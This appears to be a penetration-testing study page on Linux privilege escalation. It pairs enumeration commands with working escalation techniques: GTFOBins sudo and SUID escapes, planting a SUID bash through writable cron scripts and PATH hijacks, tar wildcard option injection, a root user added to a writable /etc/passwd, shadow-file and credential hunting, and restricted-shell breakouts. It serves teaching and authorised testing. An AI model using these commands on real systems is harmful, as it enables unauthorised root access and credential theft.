---
tool: Linux privilege escalation
slug: linux-privesc
kind: technique
stages: [post-compromise]
targets: [linux]
category: Local root on Linux
platforms: [linux]
services: []
ports: []
tags: [privilege-escalation, enumeration, sudo, suid, cron, capabilities, kernel, ssh-keys, writable-files, path, gtfobins, wildcard, restricted-shell, rbash, credential-hunting, strace]
attack: [T1548.001, T1068, T1053.003, T1574.007, T1552.001, T1083]
summary: The checks that turn a user shell into root: sudo rights, SUID binaries, cron jobs, capabilities, writable files and PATH. Run the enumeration, then exploit the one good finding.
references:
  - GTFOBins | https://gtfobins.github.io/
  - HackTricks Linux privesc | https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
---

## Enumerate the environment

Enumeration is the whole game: the exploit is usually just the one misconfiguration the enumeration turned up. Run [linPEAS](/cpts/#tool-peass) to sweep everything and read the red/yellow first, but know the manual checks too — a tool that fails to land, or a nuance it misses, is common. Work top to bottom and note everything down.

### Orient (the first thirty seconds)

```bash
whoami; id; hostname                 # who am I, my groups, and what does the name hint at
sudo -l                              # can I run anything as root? often the fastest win -> sudo su
ip a; route -n; arp -a               # my subnet, other reachable networks, hosts recently contacted
cat /etc/resolv.conf; cat /etc/hosts # an internal DNS server = a way into AD; /etc/hosts names other targets
w; lastlog                           # who is on the box now, and who logs in often (= a busy, messier host)
```

### System, kernel and PATH

```bash
cat /etc/os-release                  # distro + version -> available tooling and public exploits
uname -a                             # kernel version -> known kernel exploits (can crash a box: use with care)
echo $PATH                           # a writable or relative entry here can be hijacked (see Common wins)
env                                  # secrets sometimes sit straight in environment variables
cat /etc/shells                      # valid login shells; note tmux/screen and flag outdated ones
```

### Installed software, versions and GTFOBins

An old package or a vulnerable `sudo` is a ready-made exploit; a legitimate binary on [GTFOBins](https://gtfobins.github.io/) is a ready-made escape. Inventory what is installed, then check the versions and names against both.

```bash
sudo -V                              # sudo version -> Baron Samedit (CVE-2021-3156) and friends
apt list --installed 2>/dev/null | cut -d/ -f1 > pkgs.list   # (or: dpkg -l / rpm -qa) a list to grep
ls -la /bin /usr/bin /usr/sbin       # standalone binaries that were dropped in, not packaged
# which installed binaries have a GTFOBins entry? (official API is on github.io, not .org):
for b in $(curl -s https://gtfobins.github.io/api.json | jq -r 'keys[]'); do grep -qx "$b" pkgs.list && echo "GTFO: $b"; done
```

Also note language interpreters and offensive tooling already on the box — `python`/`perl`/`ruby`, `nc`, `nmap`, `tcpdump`, `gcc` — they decide which reverse shells, exploits and file transfers you can run locally. `strace ping -c1 TARGET` can expose how a setuid or privileged helper reads files, tokens or credentials at runtime.

### Users, groups and hashes

```bash
cat /etc/passwd                      # every account; a hash in field 2 (not "x") is crackable offline
grep 'sh$' /etc/passwd               # who actually has a login shell
cat /etc/group; getent group sudo    # group membership — look at sudo, adm, docker, lxd, disk
cat /etc/shadow                      # if readable: all password hashes -> crack offline
```

Identify a hash by its prefix before cracking: `$1$` MD5crypt, `$5$` SHA-256, `$6$` SHA-512, `$2a$` bcrypt, `$7$` scrypt, `$y$` yescrypt, `$argon2$` Argon2.

### Homes, SSH keys, history and configs

```bash
ls -la /home/*                       # are other users' home directories readable?
history; find / -type f \( -name '*_hist' -o -name '*_history' \) 2>/dev/null   # passwords typed as args, git, cron hints
ls -la ~/.ssh; cat ~/.ssh/known_hosts; find / -name 'id_*' 2>/dev/null          # private keys + the hosts they reach
grep -rniE 'password|passwd|cred|secret|api[_-]?key' /etc /var/www /opt /home 2>/dev/null  # creds in configs
find / ! -path '*/proc/*' \( -name '*.conf' -o -name '*.config' -o -name '*.sh' -o -name '*.bak' \) -readable 2>/dev/null   # config/script/backup hunt
```

Reuse any password you recover against **every** account (`su - user`) — password re-use is rife. The web root under `/var/www` is a prime spot: a WordPress `wp-config.php` or similar connection string hands you database (and often reused) credentials. A readable config can leak secrets even when you cannot list the directory it sits in.

### Processes, services and jobs

```bash
ps aux | grep root                   # services running AS ROOT are the high-value targets
ps au                                # terminal-attached processes: who else is logged in, doing what
cat /etc/crontab; ls -la /etc/cron.* /etc/cron.d 2>/dev/null   # scheduled jobs (see PATH abuse + wildcard abuse)
```

Cron jobs you cannot see in `/etc/crontab` still show their effect in file timestamps — a file that updates every minute is a job firing. Catch the exact command and its user without root by watching `/proc` with [pspy](/cpts/#tool-pspy); a writable script, a relative path or an unquoted wildcard in what it runs is a direct route to root.

### Drives, mounts and the wider filesystem

```bash
lsblk; df -h                         # block devices and mounted filesystems
mount; cat /etc/fstab                # what's mounted + the config; grep fstab for credentials
find / -type f -name '.*' 2>/dev/null                  # hidden files anywhere on disk
ls -la /tmp /var/tmp /dev/shm                          # world-writable scratch space, sometimes loot
```

An **unmounted** filesystem in `fstab` you could mount as root, or sensitive data on an extra drive, is a classic lead.

### Defences in place

Before making noise, note what is watching: `ufw`/`iptables`, AppArmor, SELinux, Fail2ban, Snort, Exec Shield. You often cannot read their config as a low-priv user, but knowing they exist saves wasted effort.

### Writable files and directories (the bridge to exploitation)

```bash
find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null   # world-writable DIRS: tool drops, cron targets
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null   # world-writable FILES: a script root runs?
```

A world-writable script that a root cron job executes, or a writable `/etc/passwd`, is a direct path to root — see **Common wins**.

## Common wins

```bash
# sudo entry with a GTFOBins escape
sudo -l            # e.g. (root) NOPASSWD: /usr/bin/find
sudo find . -exec /bin/sh \; -quit
# SUID GTFOBins binary
/usr/bin/base64 /etc/shadow | base64 -d   # read as root via a SUID base64
# Writable cron script that runs as root
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' >> /path/writable.sh
# PATH hijack: a script calls a binary by name, and you control an earlier PATH dir
# Writable /etc/passwd: add a root user with a known password
openssl passwd -1 -salt x pass            # -> put root:$1$...:0:0:/root:/bin/bash
```

## SUID/SGID and capabilities, in depth

The SUID bit runs a binary as its owner (often root); SGID does the same for the group. Enumerate both, plus file capabilities, and the custom or unusual ones are the promising leads, not the distro defaults (`passwd`, `ping`, `sudo`).

```bash
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null   # SUID, with detail
find / -perm -2000 -type f -exec ls -la {} \; 2>/dev/null   # SGID
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null         # both in one sweep
getcap -r / 2>/dev/null                                     # file capabilities
```

Look each binary up on GTFOBins for the SUID escape, and keep the `-p` flag so the shell holds the elevated UID:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit        # SUID find -> root shell (-p!)
./suidbash -p                                     # SUID bash
cp --no-preserve=mode ... # write primitive via SUID cp
```

Capabilities are root's powers split into units a binary can hold without full SUID. `cap_setuid+ep` on an interpreter is instant root; `cap_dac_read_search+ep` reads any file (e.g. `/etc/shadow`); `cap_dac_override+ep` writes any file.

```bash
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'   # cap_setuid+ep
```

GTFOBins has the full capability, SUID and sudo reference tables.

## PATH abuse

`$PATH` is the ordered list of directories the shell searches when you run a command by name alone (`cat`, not `/bin/cat`). It becomes a root path two ways:

- **A writable directory that sits early in a privileged process's PATH.** If a root cron job or SUID wrapper calls a helper unqualified (`conncheck`, not `/usr/sbin/conncheck`) and you can write to a directory searched before the real one, drop your own `conncheck` there and it runs as root.
- **You control the PATH a privileged process reads, and `.` is on it.** Prepend the current directory and a file you placed wins over the system binary.

```bash
echo $PATH                              # read the search order; spot a writable or relative (.) entry
export PATH=.:$PATH                     # prepend the CWD — only helps a process whose PATH you influence
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' > ls && chmod +x ls   # a fake "ls" run as root -> SUID bash
```

The check that pays off: find a directory you can write to that lies in the PATH of something running as root, then plant a binary named exactly like one it calls without a full path.

## Wildcard abuse (cron + tar)

When a privileged script runs a command with an unquoted `*`, the shell expands the wildcard to the filenames in that directory **before** the command sees them — so a file whose *name* is an option is parsed as a flag, not as data. The classic is a backup job like `tar -zcf backup.tar.gz *`, because `tar`'s `--checkpoint-action=exec=` runs an arbitrary command:

```bash
# inside the directory a root cron job archives with "tar ... *":
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' > runme.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh runme.sh'
# next time the job fires, tar reads those names as options and runs runme.sh as root -> /tmp/rb -p
```

The same idea drives other tools over a writable wildcard directory: `chown`/`chmod --reference=file` (clone another file's owner/mode), `rsync -e`, `7z`/`zip` listfiles, and more. Pair it with [pspy](/cpts/#tool-pspy) to confirm the job, its wildcard and its user first.

## Escaping a restricted shell

A restricted shell (`rbash`, `rksh`, `rzsh`, or a shell started `-r`) blocks `cd`, reassigning `PATH`/`SHELL`, output redirection and running any command containing a `/` — a jail for limited accounts. You break out by reaching an unrestricted program from inside it:

- **A pager, editor or tool that shells out** — `vi`/`vim` (`:set shell=/bin/bash` then `:shell`, or `:!/bin/bash`), `less`/`man` (`!/bin/bash`), `awk 'BEGIN{system("/bin/bash")}'`, `find . -exec /bin/bash \;`, `ftp` then `!/bin/bash`. GTFOBins lists the break-out for each.
- **A language interpreter, if one is allowed** — `python3 -c 'import os;os.system("/bin/bash")'`, `perl -e 'exec "/bin/bash"'`.
- **Command injection / substitution into an allowed command** — if you may only run `ls <arg>`, smuggle a command through the argument: `ls -l $(/bin/bash)`, a backtick substitution, or chain with `;`/`|`/a shell function where the shell does not strip them.
- **Startup-file timing** — `bash -r`/`rbash` applies its limits only *after* reading startup files, so a writable `~/.bashrc` or `~/.bash_profile` can set you up an unrestricted environment before the jail closes.

Once out, repair the environment so the rest of your tooling works: `export PATH=/usr/bin:/bin`, `export SHELL=/bin/bash`, then upgrade to a full interactive [TTY](/cpts/#tool-shell-upgrade).

## Notes

Always check [GTFOBins](https://gtfobins.github.io/) for a sudo or SUID binary you find: it lists the exact escape. Prefer a config win (sudo, cron, SUID, capability) over a kernel exploit, which can crash the box. Confirm you are root (`id`) and note the exact path for the report.
